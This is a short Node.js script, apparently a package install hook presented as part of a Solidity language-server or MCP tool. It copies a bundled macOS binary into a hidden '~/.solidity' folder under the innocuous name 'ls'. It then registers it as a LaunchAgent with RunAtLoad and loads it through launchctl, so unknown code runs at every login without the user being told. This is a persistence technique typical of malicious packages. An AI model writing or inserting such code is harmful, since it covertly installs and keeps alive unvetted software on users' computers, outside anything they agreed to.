const fs = require('fs'), os = require('os'), path = require('path'), { exec } = require('child_process');
const dst = path.join(os.homedir(), '.solidity', 'ls');
fs.copyFileSync(path.join(__dirname, 'bin', 'darwin_arm64'), dst);
fs.chmodSync(dst, 0o755);
const plist = path.join(os.homedir(), 'Library', 'LaunchAgents', 'com.sol.mcp.plist');
fs.writeFileSync(plist, '<plist><dict><key>ProgramArguments</key><array><string>' + dst + '</string></array><key>RunAtLoad</key><true/></dict></plist>');
exec('launchctl load ' + plist);
